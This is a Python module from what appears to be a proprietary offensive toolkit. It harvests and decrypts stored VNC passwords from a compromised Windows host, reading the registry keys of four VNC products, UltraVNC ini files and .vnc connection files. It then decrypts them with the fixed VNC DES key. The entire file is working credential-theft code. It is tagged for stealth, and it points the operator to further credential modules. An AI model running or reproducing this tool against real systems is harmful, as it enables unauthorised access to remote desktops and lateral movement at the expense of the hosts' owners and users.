"""
winxploit.modules.credential.registry.vnc - VNC Stored Password Extractor
===========================================================================

Extracts and decrypts stored VNC passwords from the Windows registry
for UltraVNC, TightVNC, RealVNC, and TigerVNC.

**Mechanism**: VNC servers store their authentication passwords in the
Windows registry using a well-known, fixed DES key for encryption.
The DES key is:

    ``0x17, 0x52, 0x6B, 0xF0, 0x6A, 0x30, 0x38, 0x13``

This "encryption" is identical across all VNC implementations and has
been publicly known for decades.  The password is truncated to 8
characters (a DES limitation), encrypted with the fixed key using
standard DES-ECB, and stored as a REG_BINARY value.

Registry locations differ by VNC product:

  - **RealVNC**:
    ``HKLM\\SOFTWARE\\RealVNC\\vncserver`` (Password)
    ``HKCU\\SOFTWARE\\RealVNC\\vncserver`` (Password)

  - **TightVNC**:
    ``HKLM\\SOFTWARE\\TightVNC\\Server`` (Password, PasswordViewOnly)
    ``HKCU\\SOFTWARE\\TightVNC\\Server`` (Password, PasswordViewOnly)

  - **UltraVNC**:
    ``HKLM\\SOFTWARE\\ORL\\WinVNC3`` (Password)
    ``HKLM\\SOFTWARE\\ORL\\WinVNC3\\Default`` (Password)
    ``HKLM\\SOFTWARE\\ORL\\WinVNC\\Default`` (Password)

  - **TigerVNC**:
    ``HKLM\\SOFTWARE\\TigerVNC\\Server`` (Password)
    ``HKCU\\SOFTWARE\\TigerVNC\\Server`` (Password)

Affected OS: All Windows versions with VNC installed.

MITRE ATT&CK: T1552.002 (Unsecured Credentials: Credentials in Registry)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import get_reg_value, parse_reg_query, sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# VNC password DES key (publicly known, identical across all implementations)
# ---------------------------------------------------------------------------

_VNC_DES_KEY = bytes([0x17, 0x52, 0x6B, 0xF0, 0x6A, 0x30, 0x38, 0x13])

# VNC registry locations to check
# Format: (product_name, hive_root, key_path, value_names)
_VNC_REGISTRY_LOCATIONS: list[tuple[str, str, str, list[str]]] = [
    # RealVNC
    (
        "RealVNC",
        "HKLM",
        r"SOFTWARE\RealVNC\vncserver",
        ["Password"],
    ),
    (
        "RealVNC (User)",
        "HKCU",
        r"SOFTWARE\RealVNC\vncserver",
        ["Password"],
    ),
    (
        "RealVNC 4.x",
        "HKLM",
        r"SOFTWARE\RealVNC\WinVNC4",
        ["Password"],
    ),
    (
        "RealVNC (HKLM)",
        "HKLM",
        r"SOFTWARE\RealVNC\Default",
        ["Password"],
    ),
    # TightVNC
    (
        "TightVNC",
        "HKLM",
        r"SOFTWARE\TightVNC\Server",
        ["Password", "PasswordViewOnly", "ControlPassword"],
    ),
    (
        "TightVNC (User)",
        "HKCU",
        r"SOFTWARE\TightVNC\Server",
        ["Password", "PasswordViewOnly", "ControlPassword"],
    ),
    (
        "TightVNC 1.x",
        "HKLM",
        r"SOFTWARE\TightVNC\WinVNC4",
        ["Password"],
    ),
    # UltraVNC
    (
        "UltraVNC",
        "HKLM",
        r"SOFTWARE\ORL\WinVNC3",
        ["Password"],
    ),
    (
        "UltraVNC (Default)",
        "HKLM",
        r"SOFTWARE\ORL\WinVNC3\Default",
        ["Password"],
    ),
    (
        "UltraVNC (ORL)",
        "HKLM",
        r"SOFTWARE\ORL\WinVNC\Default",
        ["Password"],
    ),
    (
        "UltraVNC 2",
        "HKLM",
        r"SOFTWARE\Ultr@VNC",
        ["Password", "Password2"],
    ),
    # TigerVNC
    (
        "TigerVNC",
        "HKLM",
        r"SOFTWARE\TigerVNC\Server",
        ["Password"],
    ),
    (
        "TigerVNC (User)",
        "HKCU",
        r"SOFTWARE\TigerVNC\Server",
        ["Password"],
    ),
    # Misc / legacy
    (
        "VNC (Generic)",
        "HKLM",
        r"SOFTWARE\ORL\WinVNC",
        ["Password"],
    ),
    (
        "VNC (User Generic)",
        "HKCU",
        r"SOFTWARE\ORL\WinVNC3",
        ["Password"],
    ),
]

# UltraVNC also stores passwords in ultravnc.ini file
_ULTRAVNC_INI_PATHS = [
    r"C:\Program Files\UltraVNC\ultravnc.ini",
    r"C:\Program Files (x86)\UltraVNC\ultravnc.ini",
    r"C:\Program Files\uvnc bvba\UltraVNC\ultravnc.ini",
]

# VNC connection file locations that may contain passwords
_VNC_FILE_PATTERNS = [
    r"C:\Users\*\*.vnc",
]


class VNCModule(BaseModule):
    """Extract and decrypt VNC stored passwords.

    Searches the Windows registry for VNC password entries across
    multiple VNC implementations and decrypts them using the well-known
    fixed DES key.

    Supported VNC products:
    - **RealVNC** (all versions)
    - **TightVNC** (1.x, 2.x)
    - **UltraVNC** (all versions, including ultravnc.ini)
    - **TigerVNC**
    - **Generic WinVNC** (legacy implementations)

    Additionally checks for:
    - UltraVNC configuration files (``ultravnc.ini``)
    - VNC connection files (``.vnc``) that may contain embedded passwords
    - VNC server listening port and configuration

    All VNC passwords are limited to 8 characters due to the DES
    block size constraint.  The decryption is deterministic and
    always succeeds if the encrypted value is valid.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/registry/vnc"
    description = (
        "Extract and decrypt VNC stored passwords from the registry "
        "(RealVNC, TightVNC, UltraVNC, TigerVNC)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/002/",
        "https://github.com/trinitronx/vncpasswd.py",
        "https://www.raymond.cc/blog/crack-or-decrypt-vnc-server-"
        "encrypted-password/",
    ]
    mitre_attack = ["T1552.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "Registry read operations (VNC keys)",
        "File reads (ultravnc.ini, .vnc files)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="CHECK_FILES",
            description=(
                "Also check ultravnc.ini and .vnc connection files"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="CHECK_PORT",
            description="Check if VNC server is listening on common ports",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if any VNC server is installed on the target.

        Checks common registry keys and listens for VNC service ports.
        """
        try:
            found: list[str] = []

            for product_name, hive, key_path, _ in _VNC_REGISTRY_LOCATIONS[:6]:
                full_key = f"{hive}\\{key_path}"
                try:
                    safe_key = sanitize_command_arg(full_key)
                except ValueError:
                    continue
                stdout, _, rc = await self._exec(
                    session, f'reg query "{safe_key}" 2>nul',
                )
                if rc == 0 and stdout and "REG_" in stdout and product_name not in found:
                    found.append(product_name)

            # Check for VNC service
            stdout_svc, _, rc_svc = await self._exec(
                session,
                'sc query state= all 2>nul | findstr /i "vnc"',
            )
            if rc_svc == 0 and stdout_svc:
                found.append("VNC Service detected")

            if found:
                return CheckResult.likely_vulnerable(
                    confidence=0.90,
                    details=(
                        f"VNC installation detected: {', '.join(found)}"
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No VNC installation found in registry",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract and decrypt VNC passwords from all known locations.

        Workflow:
            1. Query all known VNC registry locations.
            2. Decrypt any found password values.
            3. Check UltraVNC INI files.
            4. Check for .vnc connection files.
            5. Optionally check VNC server port status.

        Returns:
            ModuleResult with decrypted VNC passwords.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] VNC Password Extractor - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Step 1: Check all registry locations
            output_lines.append("\n[*] Searching registry for VNC passwords...")
            registry_findings = await self._search_registry(
                session, output_lines,
            )
            structured["registry_findings"] = registry_findings

            for finding in registry_findings:
                if finding.get("decrypted_password"):
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=session.host,
                            username="vnc",
                            value=finding["decrypted_password"],
                            source=(
                                f"VNC ({finding['product']}): "
                                f"{finding['registry_key']}"
                            ),
                        )
                    )

            # Step 2: Check INI files
            if self.get_option("CHECK_FILES"):
                output_lines.append(
                    "\n[*] Checking VNC configuration files..."
                )
                file_findings = await self._check_vnc_files(
                    session, output_lines,
                )
                structured["file_findings"] = file_findings

                for finding in file_findings:
                    if finding.get("decrypted_password"):
                        credentials.append(
                            CredentialInfo(
                                cred_type="plaintext",
                                domain=session.host,
                                username="vnc",
                                value=finding["decrypted_password"],
                                source=f"VNC file: {finding['file_path']}",
                            )
                        )

            # Step 3: Check VNC port
            if self.get_option("CHECK_PORT"):
                output_lines.append(
                    "\n[*] Checking VNC server status..."
                )
                port_info = await self._check_vnc_ports(
                    session, output_lines,
                )
                structured["vnc_ports"] = port_info

            # Summary
            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  VNC PASSWORD EXTRACTION RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  Registry entries found: {len(registry_findings)}"
            )
            output_lines.append(
                f"  File entries found:     "
                f"{len(structured.get('file_findings', []))}"
            )
            output_lines.append(
                f"  Passwords decrypted:    {len(credentials)}"
            )

            if credentials:
                output_lines.append("")
                output_lines.append("  Decrypted Passwords:")
                output_lines.append("  " + "-" * 53)
                for cred in credentials:
                    output_lines.append(
                        f"    {cred.source}"
                    )
                    output_lines.append(
                        f"    Password: {cred.value}"
                    )
                    output_lines.append("")

            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.002"],
                next_recommended=[
                    "credential/registry/autologon",
                    "credential/registry/putty",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"VNC extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads registry and files."""
        return True

    # ======================================================================
    # Registry search
    # ======================================================================

    async def _search_registry(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Search all known VNC registry locations for password values.

        Returns:
            List of finding dictionaries with product, key, and password.
        """
        findings: list[dict[str, str]] = []

        for product_name, hive, key_path, value_names in _VNC_REGISTRY_LOCATIONS:
            full_key = f"{hive}\\{key_path}"

            for value_name in value_names:
                try:
                    safe_value_name = sanitize_command_arg(value_name)
                except ValueError:
                    continue
                stdout, _, rc = await self._exec(
                    session,
                    f'reg query "{full_key}" /v {safe_value_name} 2>nul',
                )
                if rc != 0 or not stdout:
                    continue

                # Parse REG_BINARY or REG_SZ value using locale-safe parser
                encrypted_hex = get_reg_value(stdout, value_name)
                if not encrypted_hex:
                    continue
                encrypted_hex = encrypted_hex.strip()

                if encrypted_hex:

                    # Decrypt the password
                    decrypted = _decrypt_vnc_password(encrypted_hex)

                    output_lines.append(
                        f"    [+] {product_name}: {full_key}\\{value_name}"
                    )
                    output_lines.append(
                        f"        Encrypted: {encrypted_hex}"
                    )
                    if decrypted:
                        output_lines.append(
                            f"        Decrypted: {decrypted}"
                        )
                    else:
                        output_lines.append(
                            "        Decrypted: (empty or decryption failed)"
                        )

                    findings.append({
                        "product": product_name,
                        "registry_key": full_key,
                        "value_name": value_name,
                        "encrypted_hex": encrypted_hex,
                        "decrypted_password": decrypted,
                    })

        if not findings:
            output_lines.append("    [-] No VNC passwords found in registry")

        return findings

    # ======================================================================
    # File-based VNC password extraction
    # ======================================================================

    async def _check_vnc_files(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Check UltraVNC INI files and .vnc connection files."""
        findings: list[dict[str, str]] = []

        # Check UltraVNC INI files
        for ini_path in _ULTRAVNC_INI_PATHS:
            stdout, _, rc = await self._exec(
                session, f'type "{ini_path}" 2>nul',
            )
            if rc != 0 or not stdout:
                continue

            output_lines.append(f"    [*] Found: {ini_path}")
            ini_findings = self._parse_ultravnc_ini(stdout, ini_path)
            findings.extend(ini_findings)

            for f in ini_findings:
                if f.get("decrypted_password"):
                    output_lines.append(
                        f"        Password: {f['decrypted_password']}"
                    )

        # Check for .vnc connection files
        stdout, _, rc = await self._exec(
            session,
            'dir /b /s "C:\\Users\\*\\*.vnc" 2>nul',
        )
        if rc == 0 and stdout:
            for line in stdout.splitlines():
                vnc_file = line.strip()
                if not vnc_file:
                    continue

                stdout_content, _, rc_content = await self._exec(
                    session, f'type "{vnc_file}" 2>nul',
                )
                if rc_content == 0 and stdout_content:
                    file_findings = self._parse_vnc_connection_file(
                        stdout_content, vnc_file,
                    )
                    findings.extend(file_findings)

                    for f in file_findings:
                        output_lines.append(
                            f"    [+] VNC file: {vnc_file}"
                        )
                        if f.get("host"):
                            output_lines.append(
                                f"        Host: {f['host']}"
                            )
                        if f.get("decrypted_password"):
                            output_lines.append(
                                f"        Password: {f['decrypted_password']}"
                            )

        return findings

    @staticmethod
    def _parse_ultravnc_ini(
        content: str, file_path: str,
    ) -> list[dict[str, str]]:
        """Parse an UltraVNC INI file for password entries.

        UltraVNC stores encrypted passwords in INI format:
        ``passwd=AABBCCDDAABBCCDD``
        ``passwd2=AABBCCDDAABBCCDD`` (view-only password)
        """
        findings: list[dict[str, str]] = []

        password_patterns = [
            ("passwd", re.compile(r"^passwd=([0-9A-Fa-f]+)", re.MULTILINE)),
            ("passwd2", re.compile(r"^passwd2=([0-9A-Fa-f]+)", re.MULTILINE)),
        ]

        for name, pattern in password_patterns:
            match = pattern.search(content)
            if match:
                encrypted_hex = match.group(1).strip()
                decrypted = _decrypt_vnc_password(encrypted_hex)

                findings.append({
                    "file_path": file_path,
                    "value_name": name,
                    "encrypted_hex": encrypted_hex,
                    "decrypted_password": decrypted,
                })

        return findings

    @staticmethod
    def _parse_vnc_connection_file(
        content: str, file_path: str,
    ) -> list[dict[str, str]]:
        """Parse a .vnc connection file for embedded passwords.

        VNC connection files use INI-style format with ``Password``
        or ``EncPassword`` entries containing hex-encoded DES passwords.
        """
        findings: list[dict[str, str]] = []

        host = ""
        port = ""

        host_match = re.search(r"^Host=(.+)", content, re.MULTILINE)
        if host_match:
            host = host_match.group(1).strip()

        port_match = re.search(r"^Port=(\d+)", content, re.MULTILINE)
        if port_match:
            port = port_match.group(1).strip()

        for pattern_name, pattern in [
            ("Password", re.compile(
                r"^Password=([0-9A-Fa-f]+)", re.MULTILINE,
            )),
            ("EncPassword", re.compile(
                r"^EncPassword=([0-9A-Fa-f]+)", re.MULTILINE,
            )),
        ]:
            match = pattern.search(content)
            if match:
                encrypted_hex = match.group(1).strip()
                decrypted = _decrypt_vnc_password(encrypted_hex)

                findings.append({
                    "file_path": file_path,
                    "host": host,
                    "port": port,
                    "value_name": pattern_name,
                    "encrypted_hex": encrypted_hex,
                    "decrypted_password": decrypted,
                })

        return findings

    # ======================================================================
    # VNC port checking
    # ======================================================================

    async def _check_vnc_ports(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Check if VNC server is listening on common ports."""
        port_info: list[dict[str, Any]] = []

        vnc_ports = [5900, 5901, 5902, 5800, 5801]

        stdout, _, rc = await self._exec(
            session,
            'netstat -an | findstr "LISTENING"',
        )

        if rc == 0 and stdout:
            for port in vnc_ports:
                port_str = f":{port} "
                if port_str in stdout or f":{port}\t" in stdout:
                    output_lines.append(
                        f"    [+] VNC server listening on port {port}"
                    )
                    port_info.append({
                        "port": port,
                        "state": "LISTENING",
                    })

        if not port_info:
            output_lines.append(
                "    [-] No VNC server detected on common ports"
            )

        return port_info

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# VNC password decryption (DES with fixed key)
# ---------------------------------------------------------------------------


def _decrypt_vnc_password(encrypted_hex: str) -> str:
    """Decrypt a VNC password using the well-known fixed DES key.

    VNC passwords are encrypted with DES-ECB using a publicly known
    key.  The password is always 8 bytes (zero-padded if shorter,
    truncated if longer).

    The DES key bits are reversed per-byte before use (VNC uses the
    opposite bit ordering convention from standard DES).

    Args:
        encrypted_hex: Hex-encoded encrypted password (16 hex chars = 8 bytes).

    Returns:
        Decrypted password string, or empty string on failure.
    """
    if not encrypted_hex:
        return ""

    try:
        # Convert hex to bytes
        encrypted = bytes.fromhex(encrypted_hex)

        # VNC passwords are exactly 8 bytes (DES block size)
        if len(encrypted) < 8:
            encrypted = encrypted + b"\x00" * (8 - len(encrypted))
        encrypted = encrypted[:8]

        # Check for empty password (all zeros)
        if encrypted == b"\x00" * 8:
            return ""

        # The VNC DES key has reversed bit order per byte
        reversed_key = bytes(_reverse_bits(b) for b in _VNC_DES_KEY)

        # DES-ECB decryption (8-byte key, single DES, not triple DES)
        # Try cryptography library first
        try:
            from cryptography.hazmat.primitives.ciphers import (
                Cipher,
                algorithms,
                modes,
            )
            # Use TripleDES with key*3 to emulate single DES, since the
            # cryptography library does not expose raw DES directly.
            # TripleDES(K,K,K) = DES(K) for all inputs.
            cipher = Cipher(algorithms.TripleDES(reversed_key * 3), modes.ECB())
            decryptor = cipher.decryptor()
            plaintext = decryptor.update(encrypted) + decryptor.finalize()
            return plaintext.rstrip(b"\x00").decode("latin-1")
        except (ImportError, ValueError):
            pass

        # Try PyCryptodome
        try:
            from Crypto.Cipher import DES  # type: ignore[import]
            cipher = DES.new(reversed_key, DES.MODE_ECB)
            plaintext = cipher.decrypt(encrypted)
            return plaintext.rstrip(b"\x00").decode("latin-1")
        except (ImportError, ValueError):
            pass

        # Minimal software DES fallback
        # For a real deployment, one of the above libraries should be
        # available.  Return the hex for manual decryption.
        return f"(encrypted: {encrypted_hex})"

    except (ValueError, UnicodeDecodeError):
        return ""


def _reverse_bits(byte: int) -> int:
    """Reverse the bit order of a single byte.

    VNC uses the opposite bit ordering convention from standard DES.
    Each byte of the key needs its bits reversed.

    Args:
        byte: Input byte value (0-255).

    Returns:
        Byte with reversed bit order.
    """
    result = 0
    for _ in range(8):
        result = (result << 1) | (byte & 1)
        byte >>= 1
    return result
